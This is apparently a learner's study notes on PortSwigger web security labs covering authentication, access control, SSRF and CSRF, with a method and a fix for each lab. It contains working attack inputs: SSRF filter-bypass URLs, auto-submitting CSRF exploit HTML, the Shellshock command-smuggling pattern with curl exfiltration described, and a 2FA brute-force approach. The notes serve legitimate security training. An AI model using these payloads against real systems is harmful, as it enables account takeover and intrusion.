Lab 14 — 2FA bypass using a brute-force attack — WATCHED (Expert difficulty, Community-edition time constraint)
credentials: carlos:montoya (given)

mechanism: 2FA code (0000-9999) has no rate limiting or lockout on
  guesses, BUT entering 2 wrong codes forces a full re-login (username+
  password) before you can try again — code itself may remain valid
  across multiple login+guess cycles until actually used correctly

why this ISN'T simply "install Pro": macros/session handling rules exist
  in Burp Community Edition — the real Pro-vs-Community gap is Intruder's
  SPEED (Community is single-threaded/rate-limited), not the macro
  feature being locked away. Turbo Intruder (free BApp) is the official
  alternative for people without Pro's faster Intruder

correct approach (per official PortSwigger + community writeups):
  1. record a MACRO of the full login sequence: POST /login (creds) ->
     GET /login2 (fetch fresh CSRF token) -> POST /login2 (code guess)
  2. Settings/Project options -> Sessions -> Session Handling Rules -> Add
     -> Scope tab -> "Include all URLs"
  3. Details tab -> Rule Actions -> Add -> "Run a macro"
  4. attach this session handling rule to the Intruder attack targeting
     the mfa-code parameter on POST /login2
  5. macro auto re-authenticates (fresh session + CSRF token) every time
     Intruder's request would otherwise fail from an invalidated session
  6. may need to re-run the attack — the valid code can change mid-attack,
     landing on a value your current run already skipped past

alternative for Community users without patience for slow Intruder:
  custom Python script (asyncio/aiohttp) replicating the same login ->
  login2 -> extract CSRF/session -> guess cycle, run concurrently

why it exists: (1) 2FA code has no attempt-count limiting at all —
               resetting the SESSION (via re-login) is treated as
               sufficient protection, but it isn't, since the underlying
               code value can persist across sessions
fix: rate-limit 2FA code attempts per ACCOUNT (not per session), invalidate
     and regenerate the code on every new login attempt, and lock the
     account after a small number of total incorrect codes regardless of
     how many times the user re-authenticates

todo: revisit hands-on once comfortable building Burp macros + session
      handling rules, or when time allows for the slow Community Intruder run              
      
      
======================================================
WEB APP SECURITY — AUTHENTICATION VULNERABILITIES
======================================================      
  
Authentication vs Session Management vs Access Control:
  Authentication = confirms WHO the user is (identity)
  Session management = verifies that identity across subsequent requests
  Access control = determines WHAT that identified user is allowed to do

Three types of access control:
  VERTICAL - privilege level based (user -> admin functionality)
             bug = "I shouldn't be able to do this AT ALL"
  HORIZONTAL - same privilege level, different user's resource (user -> user)
               bug = "I can do this action, just not on someone else's data"
               THIS IS IDOR specifically
  CONTEXT-DEPENDENT - based on application STATE/SEQUENCE, not privilege or
                       ownership (e.g., skipping steps in a multi-stage process)

Broken access control = users can act outside their intended permissions

Root causes:
  1. unprotected functionality - sensitive endpoint has NO access check at all,
     just relies on the URL being unpublished ("security through obscurity")
  2. identifier-based access control trusting client input - server uses an
     ID from the REQUEST (?id=123) to fetch a resource without verifying
     that ID belongs to the requesting user = IDOR
  3. platform misconfiguration - access control only enforced client-side
     (JS), never re-checked server-side; or a URL-matching rule an attacker
     can bypass (path tricks, trailing slash, case changes)
  4. multi-step process flaws - server assumes steps happen in order,
     doesn't verify previous steps were actually completed

testing methodology: COMPARISON across identity, not across input values
  1. access a resource/action as User A (or admin), note exact request + response
  2. log out, log in as User B (different user, lower privilege, or no login)
  3. replay the EXACT SAME request
  4. same result you shouldn't get = broken access control confirmed
  same core technique family as Authentication response-differencing, but
  comparing across USER IDENTITY instead of across INPUT VALUES       
 
Lab 1 — Unprotected admin functionality — DONE
method: manually guessed common admin path names (admin, administrator,
        admin-panel, administrator-panel) until one worked with zero
        login/access check
why it exists: sensitive functionality has NO access control check at all —
               relies purely on the URL not being publicly known/linked
real-world approach: manual guessing simulates what a content discovery
                     tool (ffuf, gobuster, Burp Content Discovery) does
                     automatically with a wordlist — not a "clever payload"
                     category like SQLi/XSS, this is a CHECKING discipline
fix: enforce a real server-side access control check on every sensitive
     endpoint — never rely on an unlinked/unguessable URL as protection

Lab 2 — Unprotected admin functionality with unpredictable URL — DONE
method: same root bug as Lab 1 (no real access check), but URL is meant to
        be unguessable ("security through obscurity")
        found the actual path by viewing page source: disclosed in a
        JS attribute -- adminPanelTag.setAttribute('href', '/admin-xxxx')
why it exists: developer assumed obscurity = security; the location still
               gets exposed somewhere in the app's own client-side code
fix: same as Lab 1 — obscurity is not a substitute for a real access check

Lab 3 — User role controlled by request parameter (cookie) — DONE
credentials: wiener:peter
mechanism: server sets Admin=false cookie representing a security decision,
           then TRUSTS that same cookie's value on future requests with no
           server-side re-verification
method: intercepted login response, saw Set-Cookie: Admin=false
        changed cookie value to Admin=true via browser devtools
        refreshed -> admin panel accessible
why it exists: authorization state stored in a client-controlled cookie
               with no signing/verification — trivially forgeable
fix: never store authorization decisions in a plain, unsigned client-side
     value; verify role/permission server-side on every request using
     session-bound data, not client-supplied cookies

Lab 4 — User role can be modified in user profile — DONE
credentials: wiener:peter
mechanism: same root cause as Lab 3 (client-controlled authorization value),
           but the field (roleid) lives in a request BODY on an unrelated
           endpoint (change-email), not a cookie
discovery method: response to change-email request ECHOED BACK a "roleid"
                  field that was never sent in the request — strong signal
                  the server will also ACCEPT that field as input
method: sent POST /my-account/change-email via Repeater, added "roleid": 2
        to the request body -> 302 Found -> followed redirect -> 200 OK
        -> admin panel now accessible -> deleted carlos
why it exists: server accepts and trusts a client-supplied privilege field
               on an endpoint that was never meant to change roles
fix: never accept role/permission fields from client input on ANY endpoint;
     role changes must go through a separate, properly-authorized admin
     action, never be settable via a general profile-update endpoint
general lesson: if a response shows a field you never sent, try sending
                it back yourself — strong signal the server may honor it

pattern match across Labs 1-4:
  Labs 1-2 = NO access control check exists at all (obscurity only)
  Labs 3-4 = access control EXISTS, but the decision is based on a value
             the CLIENT controls (cookie or request body field)
  core question for every future lab in this module: "is there a check?"
  vs "is the check trustworthy?"       
 
Lab 5 — User ID controlled by request parameter — DONE
credentials: wiener:peter / target: carlos
method: GET /my-account?id=wiener -> changed id param to carlos -> 200 OK,
        API key returned directly in response
baseline IDOR case: predictable identifier (plain username) in request
                    parameter, no server-side check that it matches session

Lab 6 — User ID controlled by request parameter, unpredictable IDs — DONE
credentials: wiener:peter / target: carlos
mechanism: GUIDs used instead of usernames specifically to prevent Lab 5's
           attack (can't guess a GUID) — but the defense fails because the
           SAME GUID is leaked elsewhere in the app
method: own account uses GUID in id param; found carlos's GUID by viewing
        his blog post -> GET /blogs?userId=<carlos's GUID> -> reused that
        GUID in GET /my-account?id=<guid> -> got carlos's API key
general lesson: "unpredictable" identifiers only help if they never leak
                anywhere else in the app — always check OTHER features
                (posts, comments, profile links) for the same ID exposed
                in a different context

Lab 7 — User ID controlled by parameter, data leakage in redirect — DONE
credentials: wiener:peter / target: carlos
mechanism: access control DOES eventually fire (server sends a 302 redirect,
           implying "you're not allowed here") but the full account page
           body — including carlos's API key — was already written into
           the response BEFORE the redirect was issued
           a browser following the redirect normally would never show this
           body; viewing the RAW response (Burp/curl) reveals it anyway
method: GET /my-account?id=carlos -> 302 Found -> read the response BODY
        directly (not just the redirect target) -> API key was already
        present in the leaked body content
why distinct from Lab 5: the check technically ran, it just ran too late —
                          after sensitive data was already serialized into
                          the response
fix: never write sensitive data into a response body before an access
     control check has fully completed and confirmed authorization

Lab 8 — User ID controlled by request parameter, password disclosure — DONE
credentials: wiener:peter / target: administrator (chained to delete carlos)
mechanism: chains TWO separate bugs
  1. IDOR (same as Lab 5) — id param swappable to any account
  2. type="password" is VISUAL masking only — actual plaintext value sits
     directly in the HTML value attribute, fully readable in page source/
     response regardless of input type — never a real security control
method: GET /my-account?id=administrator -> masked password field's value
        attribute contained admin's real plaintext password in the HTML
        -> logged in as administrator:<leaked password> -> deleted carlos
why it exists: (1) missing access control on id param (2) developer treated
               HTML input type="password" as if it were a server-side
               protection — it only affects rendering, not data exposure
fix: (1) standard IDOR fix — verify id belongs to session (2) NEVER
     pre-fill any password field with the real password, masked or not —
     if a form needs to indicate "password is set," use a placeholder,
     never the actual value

Lab 9 — Insecure direct object references (chat transcripts) — DONE
target: carlos
mechanism: chat transcripts stored as SEQUENTIAL, PREDICTABLE static
           filenames (1.txt, 2.txt, ...) with no access control on which
           transcript a user can download — IDOR via guessable resource
           naming, no id/username PARAMETER involved at all, just a
           guessable file path pattern
method: own transcript was /download-transcript/2.txt -> guessed
        /download-transcript/1.txt -> 200 OK, plaintext transcript
        contained carlos's actual password (he gave it to a "support
        agent" to confirm it) -> logged in as carlos:<password from chat>
why it exists: static, incrementing filenames with zero ownership check —
               same IDOR root cause as ID parameters, just a different
               resource-naming pattern (files, not query params)
separate lesson embedded in the transcript content (not the technical
  vuln itself): real-world social engineering / bad security hygiene —
  never share your actual password with ANYONE, including support staff;
  a legitimate support agent never needs to see your actual password to
  "confirm" it
fix: use unpredictable, access-controlled identifiers/paths for ANY
     resource containing sensitive data — sequential file/ID names are
     an IDOR risk regardless of whether they appear in a URL parameter
     or a file path

pattern match across Labs 5-9: same root cause (missing ownership check
  on a resource identifier) expressed through FIVE different surfaces —
  URL parameter with predictable value (5), URL parameter with leaked
  "unpredictable" value (6), data leaked in a redirect body before the
  check completes (7), IDOR chained with a second unrelated bug for
  privilege escalation (8), and predictable file paths instead of
  parameters entirely (9). IDOR is not one specific technique — it's a
  root cause that can surface anywhere an app uses a client-visible
  identifier to fetch a resource.
  
Lab 10 — URL-based access control circumvented via X-Original-URL — DONE
mechanism: front-end proxy only inspects the actual URL PATH of a request
           to decide what's blocked; back-end framework honors a custom
           X-Original-URL header as a routing override (legitimate feature
           for reverse-proxy setups) — two layers make security decisions
           based on DIFFERENT information about the same request
method: GET / HTTP/2 with header X-Original-Url: /admin -> front-end sees
        an allowed path (/), back-end routes to /admin anyway -> 200 OK
        confirmed admin access, then combined query param + header:
        GET /?username=carlos HTTP/2, X-Original-Url: /admin/delete
        -> deleted carlos, front-end never saw "/admin/delete" in the
        actual request line
why it exists: trust mismatch between front-end and back-end routing logic
fix: enforce access control at a single, authoritative layer that sees the
     TRUE effective path (post-header-processing), not the front-end's
     naive view of the request line alone

Lab 11 — Method-based access control circumvented — DONE
mechanism: access control middleware only enforced restrictions for the
           POST method on /admin-roles — GET requests to the same endpoint
           reached the same underlying handler logic without the check
method: POST /admin-roles (blocked for non-admin) -> changed to
        GET /admin-roles?username=wiener&action=upgrade with own session
        -> succeeded, self-promoted to admin
why it exists: access control gate assumed one specific HTTP method would
               always be used, framework still routes other methods to
               the same functionality
fix: enforce access control independent of HTTP method — check must apply
     to the ENDPOINT/action, not one specific verb used to reach it

Lab 12 — Multi-step process, no access control on one step — DONE
mechanism: two-step role-change process; access control check exists ONLY
           on step 1 (the "propose" request) — step 2 (the "confirm"
           request) assumes step 1 already validated the actor, never
           independently re-checks privilege itself
method: step 1 (POST with username=carlos) blocked when tampered with own
        session -> sent step 2 DIRECTLY instead:
        POST /admin-roles, action=upgrade&confirmed=true&username=wiener
        -> 302 Found, self-promoted, step 1 never touched
why it exists: context-dependent access control assumed a fixed sequence
               of steps; nothing enforces that step 2 can only be reached
               after step 1 actually completed
fix: every step in a multi-step sensitive process must independently
     verify authorization — never assume prior steps in a sequence were
     actually followed

Lab 13 — Referer-based access control — DONE
mechanism: access control decision based on the Referer header claiming
           the request originated from /admin — Referer is ENTIRELY
           client-controlled and provable by nothing; a tool can set it
           to any value regardless of actual navigation history
method: captured admin's real request/Referer format while logged in as
        administrator -> swapped session + username to own (wiener),
        kept Referer: .../admin unchanged -> self-promoted successfully
why it exists: "claims it came from an admin page" was treated as proof
               of being an admin — a header value is not an identity check
fix: never use Referer (or any other client-supplied header) as an
     authorization mechanism — verify actual session/role server-side
 
 
======================================================
WEB APP SECURITY —  SSRF (SERVER-SIDE REQUEST FORGERY)
======================================================
What SSRF is: attacker makes the SERVER ITSELF send a request to a URL/location
              of the attacker's choosing, instead of where the app intended
              the vulnerable server acts as the attacker's proxy — server
              makes the request, not the attacker's own browser

where it comes from: any feature where server fetches a URL on user's behalf
  - "check if this URL is reachable"
  - "fetch a preview image/thumbnail from this link"
  - "import a document from a URL"
  - webhooks
  - PDF generation from a URL
  - internal microservice calls based on user input

why it's dangerous - the core insight:
  the server sits in a PRIVILEGED NETWORK POSITION the attacker can't reach
  directly. SSRF lets attacker borrow the server's network position.
  targets normally unreachable from outside:
    - internal-only services/admin panels/APIs (no external exposure)
    - cloud metadata endpoints: http://169.254.169.254/ (AWS/Azure/GCP) -
      exposes instance credentials/IAM tokens - THE classic real-world
      SSRF-to-cloud-credential-theft technique
    - localhost/127.0.0.1 - services assuming "only the server can reach
      this" is a security boundary - SSRF breaks that assumption
    - firewall bypass - internal IP ranges blocked from external traffic,
      but traffic FROM the trusted server to that range is often allowed

two categories:
  BASIC SSRF - forged request's response is visible directly in the app's
               own response (e.g. price-checker shows you the fetched
               page's content back)
  BLIND SSRF - no response visible at all; detect via OUT-OF-BAND technique
               (point server at attacker-controlled domain, watch own
               server logs for the incoming request) - same detection
               principle as XSS cookie exfiltration via exploit server

validation bypass techniques (where the actual skill lives - flawed
  blocklists/allowlists, not "no validation at all"):
  - alternate IP representations to bypass 127.0.0.1 blocklist:
    http://127.1, decimal IP notation, http://0.0.0.0
  - OPEN REDIRECT on an allowed domain: app allows trusted-site.com,
    but trusted-site.com has an open redirect elsewhere -> allow-check
    passes on the allowed domain, then redirect sends request anywhere
  - allowed-domain string tricks: http://attacker.com@trusted-site.com
    (userinfo trick) or http://trusted-site.com.attacker.com (subdomain
    trick) to satisfy a naive "contains trusted-site.com" check

testing methodology: find any feature where the app fetches a URL you
  influence -> try pointing it at 127.0.0.1/internal IPs/cloud metadata
  endpoint -> if blocked, test bypass techniques above -> confirm via
  visible response (basic) or OOB callback (blind)   

Lab 1 — Basic SSRF against the local server — DONE
mechanism: stockApi parameter takes a full URL, server fetches it with
           ZERO validation/allowlist — will request ANY url handed to it
method: normal request: stockApi=http://stock.weliketoshop.net:8080/
        product/stock/check?productId=1&storeId=1
        changed to: stockApi=http://localhost/admin -> 200 OK, admin
        panel content returned directly in the app's own response
        found delete link in the returned admin page ->
        stockApi=http://localhost/admin/delete?username=carlos
        -> 302 Found, carlos deleted
category: BASIC SSRF (not blind) — response was visible directly in the
          app's response, could read the admin page content and confirm
          the deletion result
why localhost worked: admin panel runs on the SAME machine as the web app
                      itself (not a separate internal network) — reachable
                      via localhost, just not linked/exposed to external
                      users. Same "unlinked isn't the same as protected"
                      lesson as Access Control Lab 1, but reached via a
                      request forgery instead of a guessed URL path
why it exists: no validation/allowlist at all on the server-side fetch —
               the server will request whatever URL it's given
fix: allowlist the specific internal hosts/URLs the feature is meant to
     reach; never let user input directly control the full destination
     of a server-side request

Lab 2 — Basic SSRF against another back-end system (internal network scan) — DONE
mechanism: same stockApi parameter, zero validation as Lab 1 — used to
           scan an ENTIRE internal subnet, not just reach one known host

method: sent base request to Intruder, set the last IP octet as the
        payload position, swept 0-254 on port 8080 with no path
        most addresses -> 500 Internal Server Error (connection-level
        failure, nothing listening there at all)
        192.168.0.226 -> 404 Not Found -- THIS is the real signal, not
        a 200. A 404 still means a REAL web server responded (just not
        at the base path) vs a 500 meaning no connection could be made
        at all -- host discovery via SSRF = any real HTTP status vs a
        connection failure, not "look for 200 specifically"
        added /admin path to the found host -> 200 OK, admin panel content
        returned -> found delete link -> stockApi=http://192.168.0.226:8080/
        admin/delete?username=carlos -> 302 Found, carlos deleted

why this matters as a technique: SSRF isn't just "reach one known internal
  service" -- it can be used as an internal PORT/HOST SCANNER, using the
  vulnerable server's own network position to map out what exists on a
  subnet the attacker could never directly reach or scan themselves
  (same "borrow the server's network position" concept from the theory
  section, now applied to active discovery rather than a single target)

why it exists: no validation/allowlist on the stockApi parameter (same
               root cause as Lab 1), combined with the server being
               positioned on an internal subnet unreachable externally
fix: same as Lab 1 — allowlist specific internal hosts; additionally,
     network segmentation should prevent the web server itself from
     being able to reach arbitrary internal hosts on arbitrary ports
     in the first place (defense in depth beyond just app-level fixes)     
 
Lab 3 — SSRF with blacklist-based input filter — DONE
mechanism: TWO separate weak blacklist defenses stacked together

defense 1 - incomplete IP blocklist:
  http://localhost/ and http://127.0.0.1/ -> blocked
  http://127.1/ -> 200 OK (bypass)
  why it works: 127.1 is a valid ALTERNATE representation of 127.0.0.1 --
  many IP parsers accept shorthand/non-standard notations that still
  resolve to the same address, but a naive blocklist only matches the
  exact string "127.0.0.1" or "localhost", not every equivalent form

defense 2 - character-level filtering on the path, bypassed via
  double URL-encoding:
  http://127.1/admin -> blocked ("External stock check blocked")
  single-encoded first 3 letters -> still blocked
  double-encoded -> 200 OK
  why it works: app performs ONE layer of URL-decoding before running its
  filter check -- a single-encoded value gets decoded back to the blocked
  raw text before the check runs, so it's still caught; a DOUBLE-encoded
  value survives that one decode pass still looking encoded (passes the
  filter), then gets decoded a SECOND time later when the request is
  actually parsed/sent -- becoming the real blocked text only after
  validation already passed

method: stockApi=http://127.1/%25%36%31%25%36%34%25%36%64in/delete?
        username=carlos -> 200 OK -> carlos deleted

why it exists: blocklists enumerate specific bad strings/characters instead
               of understanding the full space of equivalent representations
fix: never rely on a blocklist for SSRF protection -- blocklists are
     inherently incomplete (attacker only needs ONE unlisted equivalent
     form). Use a strict allowlist instead, and validate against the
     fully-decoded, fully-resolved value, not the raw input string
     
Lab 4 — SSRF with whitelist-based input filter — DONE
mechanism: whitelist checks that "stock.weliketoshop.net" appears somewhere
           in the stockApi value (naive substring check) rather than
           correctly parsing the URL and checking the actual HOST component

key URL concept - userinfo and fragment:
  http://userinfo@host/path -- userinfo is data BEFORE @, host is what
    comes AFTER @ -- by itself this doesn't bypass anything, since the
    real destination host is still correct
  http://host#fragment -- fragment (#...) is NEVER SENT to the server at
    all, stripped by the client before the request goes out -- but a
    naive string-based filter still SEES the fragment text since it's
    checking the whole string, not the parsed/actual destination

the bypass: http://localhost#@stock.weliketoshop.net
  parser interprets "localhost" as the REAL host (# starts the fragment,
  discarding everything after it, including stock.weliketoshop.net)
  actual request goes to localhost
  naive filter sees the full string, finds "stock.weliketoshop.net"
  present as a substring somewhere -> passes validation
  VALIDATOR and ACTUAL HTTP CLIENT disagree about what the real host is

encoding needed: single %23 (encoded #) got mishandled/stripped somewhere
  before reaching the check; DOUBLE encoding (%2523) survives one decode
  pass as %23 (passes the naive check without looking like a special
  char), then decodes AGAIN later when the URL is actually parsed for the
  real request -> becomes the real # -> splits off the fragment as
  intended. Indicates app does one layer of URL-decoding on input before
  validating

method: stockApi=http://localhost%2523@stock.weliketoshop.net/admin/
        delete?username=carlos -> 200 OK -> carlos deleted

why it exists: validator does STRING pattern matching instead of proper
               URL parsing; doesn't account for userinfo/fragment syntax
fix: parse the URL properly and check the actual resolved HOST component
     against the whitelist, never do substring/pattern matching on the
     raw URL string

general SSRF filter-bypass principle (applies beyond just this lab): find
  where the VALIDATION LOGIC's understanding of a value diverges from how
  that value is ACTUALLY used downstream -- Lab 3 exploited incomplete
  blocklist coverage + double-decoding; Lab 4 exploits substring matching
  vs real URL structure -- both are the same underlying idea, expressed
  through different mechanisms
   
Lab 5 — SSRF with filter bypass via open redirection — DONE
mechanism: chains TWO SEPARATE vulnerabilities together

vuln 1 - SSRF filter restricts stockApi to LOCAL/same-app paths only
  http://192.168.0.12:8080/admin -> "Invalid external stock check url"
  filter correctly rejects anything that LOOKS external

vuln 2 - open redirect on an unrelated endpoint
  GET /product/nextProduct?currentProductId=1&path=<any URL>
  confirmed by testing path=https://www.google.com/ -> 302 Found,
  followed it -> landed on google.com, proving NO validation on
  redirect destination

the chain: stockApi filter only checks that the SUPPLIED URL looks local
  -- it has no way to know that a local URL might ITSELF redirect
  somewhere external once actually followed
  1. stockApi=/product/nextProduct?currentProductId=1&path=http://
     192.168.0.12:8080/admin  -> PASSES filter (looks like a local path)
  2. server fetches this local path (the open redirect endpoint)
  3. that endpoint reads its own path param, issues a redirect to the
     internal admin IP
  4. server's HTTP client automatically FOLLOWS the redirect -> lands on
     the real internal admin panel, despite the original URL never
     looking external

method: stockApi=/product/nextProduct?currentProductId=1&path=http://
        192.168.0.12:8080/admin -> 200 OK, admin content returned ->
        found delete link -> stockApi=/product/nextProduct?
        currentProductId=1&path=http://192.168.0.12:8080/admin/
        delete?username=carlos -> carlos deleted

why it exists: SSRF filter validates the SUPPLIED url, but never accounts
               for what happens AFTER that url is followed (a redirect
               elsewhere) -- validation happens too early in the chain
fix: (1) fix the open redirect independently -- validate/allowlist
     redirect destinations on ANY endpoint that redirects based on user
     input (2) SSRF-fetching code should disable automatic redirect-
     following, or re-validate the FINAL destination after every redirect
     hop, not just the initially-supplied URL

general lesson: an SSRF protection can be logically airtight on its own
  and still be defeated by an ENTIRELY UNRELATED bug (open redirect)
  elsewhere in the same app. Always check whether "safe-looking" input
  could lead somewhere unsafe once actually followed/processed -- this
  is a real vulnerability-CHAINING technique, distinct from Labs 3-4
  which broke the filter's own internal logic directly
  
Lab 6 — Blind SSRF with out-of-band detection — WATCHED (Burp Community
  Edition does not support Collaborator, requires Burp Pro)
  
mechanism: analytics feature fetches whatever URL is in the Referer header
  on product page load -- but the fetch's response is NEVER shown back to
  the user in any way -- true BLIND SSRF, no visible feedback whatsoever

why response-based detection (Labs 1-5 style) doesn't work here: nothing
  in the app's own output changes based on whether the fetch succeeds,
  fails, or where it goes -- need an INDEPENDENT way to prove the request
  happened at all

technique - out-of-band (OOB) detection via Burp Collaborator:
  Collaborator generates a unique, disposable subdomain and silently logs
  any DNS lookup / HTTP request that ever hits it, from anywhere
  put the generated Collaborator domain into the Referer header instead
  of a real URL -> send request -> "poll" Collaborator's log
  an interaction appearing = undeniable proof the server-side code
  actually fetched that URL, even though the app itself showed nothing
  conceptually identical to Authentication's exploit-server cookie
  exfiltration technique (Lab 8/10) -- using an external listener as
  proof instead of the app's own response

why it exists: analytics feature fetches attacker-controlled Referer
               value with zero validation and zero visibility -- the
               "blind" nature doesn't make it less dangerous, just
               harder to DETECT
fix: never fetch arbitrary attacker-controlled headers server-side;
     if analytics needs referrer data, validate/allowlist it strictly

Lab 7 — Blind SSRF with Shellshock exploitation — WATCHED (Requires Burp Pro — plus requires
  crafting/understanding a Shellshock payload)

mechanism: chains Lab 6's blind-SSRF-via-Referer technique with the
  Shellshock vulnerability (CVE-2014-6271) on an internal 192.168.0.X
  server on port 8080

what Shellshock is: certain older Bash versions execute arbitrary
  commands smuggled inside a specially crafted environment variable,
  using the pattern: () { :; }; <command>
  if user input reaches an environment variable passed to a vulnerable
  Bash shell (common in old CGI scripts), this achieves REMOTE COMMAND
  EXECUTION, not just a fetched URL

the chain:
  1. no direct network path to the internal 192.168.0.X target exists
  2. but Lab 6's blind SSRF via Referer header CAN reach it (server-side
     fetch, not attacker's own browser)
  3. Referer payload = Shellshock string targeting the internal IP:port,
     e.g. () { :; }; <command that curls output to Collaborator domain>
  4. internal server's vulnerable CGI script processes the string as an
     environment variable -> Shellshock bug triggers -> command actually
     EXECUTES on that internal machine
  5. still blind (no direct response) -> payload itself exfiltrates the
     result via A SECOND out-of-band request -- pipes command output
     (OS username) into a curl request aimed at Collaborator -> answer
     shows up in Collaborator's logged interaction

why this matters beyond Lab 6: Lab 6 proves SSRF exists (arbitrary
  fetch capability). Lab 7 shows the REAL-WORLD ceiling of that access --
  pivoting from "server will fetch a URL for me" to full remote code
  execution + data exfiltration on an internal machine never directly
  reachable, entirely blind throughout

why it exists: (1) same blind SSRF root cause as Lab 6 (2) unpatched
               legacy Bash on an internal server reachable only via SSRF
fix: (1) same as Lab 6 (2) patch Shellshock-vulnerable Bash versions;
     network segmentation should also prevent the web server itself from
     reaching arbitrary internal hosts/ports in the first place

======================================================
WEB APP SECURITY —  CSRF (CROSS-SITE REQUEST FORGERY)
======================================================  
What CSRF is: attacker tricks a victim's browser into sending a state-
              changing request to a site the victim is authenticated on,
              WITHOUT the victim intending or knowing it happened
              attacker never reads anything, never steals a session token
              -- exploits that browsers AUTOMATICALLY attach cookies to
              every request sent to a domain, regardless of which page
              triggered that request

root cause in one sentence: server cannot distinguish "a request the user
  genuinely intended to send" from "a request their browser was tricked
  into sending" -- both look identical (valid cookie, correct destination,
  well-formed params). Vulnerability is LACK OF PROOF OF INTENT, not
  broken authentication -- the user really is logged in

three required conditions:
  1. a RELEVANT/STATE-CHANGING action exists (transfer money, change
     email, delete account) -- pointless against pages that only display
     data
  2. COOKIE-BASED session handling -- the entire attack depends on the
     browser's automatic cross-site cookie attachment behavior
  3. NO UNPREDICTABLE REQUEST PARAMETERS -- attacker must be able to
     construct the entire request in advance; only the cookie (filled in
     automatically by victim's browser) can be missing

two exploitation types:
  GET-based CSRF -- state-changing action fires via a simple GET request
    easiest to exploit: NO form needed, no click needed
    <img src="https://target.com/email/change?email=attacker@evil.com">
    fires automatically the instant the image tries to load
  POST-based CSRF -- action requires a POST body, needs a small amount
    of attacker page machinery: auto-submitting hidden form
    <form action="https://target.com/email/change" method="POST">
      <input type="hidden" name="email" value="attacker@evil.com">
    </form>
    <script>document.forms[0].submit()</script>
    victim visits attacker's page -> form auto-submits via JS instantly
    -> browser attaches victim's real session cookie automatically

prevention (why each one works):
  CSRF TOKENS -- random, unpredictable, per-session/per-request token
    embedded in every form; request must include the exact matching
    token to succeed. Attacker's cross-site page can't read the real
    page's token (same-origin policy blocks it) -- directly defeats
    condition 3 by ADDING an unpredictable parameter
  SAMESITE COOKIES (Strict/Lax) -- tells browser NOT to attach this
    cookie to requests originating from a different site -- attacks
    the actual ROOT mechanism (automatic cross-site cookie attachment)
    rather than adding a token check
  Referer/Origin header validation -- verify request actually came from
    own domain -- weaker/defense-in-depth, headers can sometimes be
    stripped/manipulated in edge cases
  re-authentication for sensitive actions (re-enter password) -- even if
    CSRF succeeds in submitting the request, attacker can't supply
    something they don't know

testing methodology: find a state-changing action -> check if it uses
  cookie-based sessions -> check if a CSRF token (or other unpredictable
  param) is required and actually VALIDATED server-side (not just
  present but ignored) -> if missing/unvalidated, build a PoC page
  (auto-submitting form or img tag) to prove exploitability
  
Lab 1 — CSRF vulnerability with no defenses — DONE
credentials: wiener:peter (own account, self-targeting per lab design)

verified all 3 CSRF conditions before building the exploit:
  1. relevant/state-changing action -- POST /my-account/change-email
  2. cookie-based session handling -- confirmed via Cookie: session=...
     in the request, server relies purely on this to identify the user
  3. no unpredictable parameters -- request body was ONLY email=...,
     no CSRF token, no re-entered password, nothing attacker doesn't
     already fully control

exploit HTML:
  <html><body>
    <h1>Hello World</h1>
    <iframe style="display:none" name="csrf-iframe"></iframe>
    <form action="https://TARGET/my-account/change-email" method="post"
          target="csrf-iframe" id="csrf-form">
      <input type="hidden" name="email" value="attacker-controlled@evil.com">
    </form>
    <script>document.forms[0].submit()</script>
  </body></html>
  hosted on exploit server -- victim visiting the page triggers auto-submit

why the hidden iframe matters (stealth technique, not just lab formality):
  WITHOUT target="csrf-iframe": form submission navigates the ENTIRE
  visible page to the response -- victim sees a blank/odd page, a visible
  clue something happened
  WITH hidden iframe target: form response loads INSIDE the invisible
  iframe -- victim's visible page (Hello World) never changes at all --
  attack is completely invisible while state change happens silently
  general technique: always target form submissions to a hidden iframe
  in real CSRF PoCs, not just when a lab explicitly requires it

why it exists: server performs the email change based purely on a valid
               session cookie, no proof the USER actually intended this
               specific request (matches the CSRF root cause exactly)
fix: implement a CSRF token validated server-side on this endpoint (see
     CSRF theory section) and/or SameSite cookie attribute
     
Lab 2 — CSRF where token validation depends on request method — DONE
credentials: wiener:peter

mechanism: server's CSRF-token validation logic only EXECUTES when the
  request method is POST -- the underlying change-email functionality
  itself still accepts GET requests to trigger the same action, but the
  code path that checks for a csrf parameter is never invoked for GET

method: same request, same endpoint, method changed from POST to GET,
  csrf parameter omitted entirely
  <form action=".../my-account/change-email" method="get" target=
  "csrf-iframe"><input type="hidden" name="email" value="..."></form>
  <script>document.forms[0].submit()</script>
  -> email changed, no token required at all

why it exists: CSRF protection was implemented as method-specific
  middleware/logic (only guards POST) rather than protecting the
  ENDPOINT/ACTION regardless of which HTTP method reaches it
fix: enforce CSRF token validation for the endpoint/action itself,
  independent of HTTP method -- ideally also reject unexpected methods
  outright if the action was only ever meant to be reached via POST

Lab 3 — CSRF where token validation depends on token being present — DONE
credentials: wiener:peter

mechanism: server validates the csrf token VALUE only if the parameter
  is present in the request at all -- there is no separate check
  enforcing that the parameter must exist in the first place
  wrong token value -> 400 "Invalid CSRF token" (validation runs, fails)
  token parameter OMITTED entirely -> 302 Found (validation never runs,
  request proceeds as if there were no protection at all)

method: same exploit HTML as Lab 1, simply never including a csrf field
  at all -- request succeeds without any token whatsoever

why it exists: validation logic checks "IF token present, does it match"
  but never enforces "token MUST be present" as its own separate rule --
  protection exists and works correctly, but is entirely OPTIONAL
distinct from Lab 1: Lab 1 = no CSRF protection exists at all
                      Lab 3 = protection EXISTS and works, but attacker
                      can simply choose not to trigger it by omitting
                      the field
fix: explicitly require the csrf parameter to be present AND valid --
     missing parameter must be treated as a validation failure, not a
     free pass

Lab 4 — CSRF where token is not tied to user session — DONE
credentials: wiener:peter / carlos:montoya (two accounts used to prove
             the bug)

mechanism: token IS mandatory here (missing token -> rejected, unlike
  Lab 3) and IS checked for authenticity (must be a real, previously-
  issued token) -- but is NEVER checked against the session/account
  actually making the request. Token validated for "is this real" but
  not "does this belong to you"

method: logged in as carlos, inspected page, captured HIS valid csrf
  token -> built exploit form using carlos's token but targeting
  wiener's session/account -> server accepted it (any valid token
  works regardless of which account it was issued to)
  needed TWO real accounts specifically to prove this -- can't detect
  this bug from a single account's traffic alone, since one account's
  own token always "belongs" to it trivially

why it exists: token generation/storage is not bound to the session
  that requested it -- server checks a global pool of "valid tokens
  that exist" instead of "is this THE token for THIS session"
fix: bind each CSRF token explicitly to the session that generated it;
     validation must check token-to-session ownership, not just
     token authenticity against a general valid-token list

Lab 5 — CSRF where token is tied to non-session cookie — DONE (fix confirmed via outside troubleshooting)
credentials: wiener:peter / carlos:montoya

mechanism: csrf token validated against a SEPARATE cookie (csrfKey), not
  the session -- proven by testing carlos's token+key pair against
